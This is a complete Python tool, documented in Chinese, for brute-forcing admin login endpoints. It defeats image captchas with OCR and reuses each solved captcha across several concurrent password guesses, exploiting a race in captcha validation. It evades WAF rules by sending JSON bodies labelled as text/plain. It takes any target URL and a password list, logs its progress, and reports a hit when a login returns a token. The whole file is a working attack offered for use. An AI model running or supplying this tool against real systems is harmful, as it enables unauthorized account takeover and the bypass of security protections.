#!/usr/bin/env python3
"""captcha_race_bruteforce.py — 图形码 + WAF 登录面通用爆破器

两个核心手法（详见 SKILL.md §1 / §3）：
  1) Content-Type: text/plain 走私 JSON 请求体，绕过只匹配 json/form 的 WAF 弱口令规则；
  2) 验证码校验竞态：同一 captcha_id+code 并发 N 个不同口令，一次 OCR 换 N 次尝试。

用法:
  python3 captcha_race_bruteforce.py \
      --base https://target/api/admin \
      --user admin --pwlist pw.txt --concurrency 5

可选（不同产品字段名不同，从 bundle 里抠，别猜）:
  --captcha-path /captcha  --login-path /login \
  --field-user username --field-pass password \
  --field-cid captcha_id --field-code captcha \
      --cid-key captcha_id --img-key captcha_img

依赖: requests 或 stdlib、Pillow、ddddocr。断点续跑：已测组合写入 --log。
"""
import argparse, base64, io, json, os, sys, time
from concurrent.futures import ThreadPoolExecutor

import ddddocr
from PIL import Image, ImageOps

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
OCR = ddddocr.DdddOcr(show_ad=False)


def http(url, data=None, ctype=None, headers=None, timeout=15):
    """极简 HTTP；用 curl 避免依赖，便于在受限环境跑。"""
    import subprocess
    cmd = ["curl", "-s", "-k", "-m", str(timeout), "-H", f"User-Agent: {UA}"]
    if data is not None:
        cmd += ["-X", "POST", "-H", f"Content-Type: {ctype}", "--data-binary", data]
    for h in (headers or []):
        cmd += ["-H", h]
    cmd.append(url)
    return subprocess.run(cmd, capture_output=True, text=True).stdout


def solve(img_b64):
    raw = base64.b64decode(img_b64.split(",", 1)[1])
    im = Image.open(io.BytesIO(raw)).convert("L")
    im = ImageOps.autocontrast(im).resize((im.width * 3, im.height * 3), Image.LANCZOS)
    b = io.BytesIO(); im.save(b, format="PNG")
    return OCR.classification(b.getvalue())


def get_captcha(a):
    try:
        d = json.loads(http(a.base + a.captcha_path))["data"]
        return d[a.cid_key], d[a.img_key]
    except Exception:
        return None, None


def attempt(a, cid, code, pw):
    body = json.dumps({a.field_user: a.user, a.field_pass: pw,
                       a.field_cid: cid, a.field_code: code})
    out = http(a.base + a.login_path, body, ctype="text/plain")
    try:
        return pw, json.loads(out)
    except Exception:
        return pw, {"raw": out[:120]}


def main():
    p = argparse.ArgumentParser()
    p.add_argument("--base", required=True)
    p.add_argument("--user", default="admin")
    p.add_argument("--pwlist", required=True)
    p.add_argument("--concurrency", type=int, default=5)
    p.add_argument("--log", default="race_bruteforce.log")
    p.add_argument("--captcha-path", default="/captcha")
    p.add_argument("--login-path", default="/login")
    p.add_argument("--field-user", default="username")
    p.add_argument("--field-pass", default="password")
    p.add_argument("--field-cid", default="captcha_id")
    p.add_argument("--field-code", default="captcha")
    p.add_argument("--cid-key", default="captcha_id")
    p.add_argument("--img-key", default="captcha_img")
    a = p.parse_args()

    done = set()
    if os.path.exists(a.log):
        for line in open(a.log, errors="ignore"):
            if ": " in line:
                try:
                    u, rest = line.split(": ", 1)
                    done.add((u.split("] ")[-1], rest.split(" ")[0]))
                except Exception:
                    pass
    todo = [l.strip() for l in open(a.pwlist, errors="ignore")
            if l.strip() and (a.user, l.strip()) not in done]
    print(f"todo={len(todo)} user={a.user} concurrency={a.concurrency}", flush=True)

    log = open(a.log, "a")
    i, t0 = 0, time.time()
    while i < len(todo):
        chunk = todo[i:i + a.concurrency]
        cid = img = None
        for _ in range(5):
            cid, img = get_captcha(a)
            if cid:
                break
            time.sleep(0.5)
        if not cid:
            time.sleep(2); continue
        code = solve(img)
        with ThreadPoolExecutor(max_workers=len(chunk)) as ex:
            res = list(ex.map(lambda pw: attempt(a, cid, code, pw), chunk))
        for pw, j in res:
            msg = str(j.get("msg", "")) + str(j.get("raw", ""))
            if "验证码" in msg or "captcha" in msg.lower():
                continue          # OCR 错，不算尝试
            log.write(f"[{int(time.time())}] {a.user}: {pw} -> "
                      f"{json.dumps(j, ensure_ascii=False)[:160]}\n")
            log.flush()
            if j.get("code") in (200, 0) and (j.get("data") or "token" in json.dumps(j)):
                print(f"HIT {a.user}:{pw} {json.dumps(j, ensure_ascii=False)[:300]}", flush=True)
                return
        i += len(chunk)
        if i % 50 == 0:
            el = time.time() - t0
            print(f"progress {i}/{len(todo)}  {round(el)}s  {round(i/max(el,1),2)}/s", flush=True)
    print(f"DONE {len(todo)} tested, no hit", flush=True)


if __name__ == "__main__":
    main()
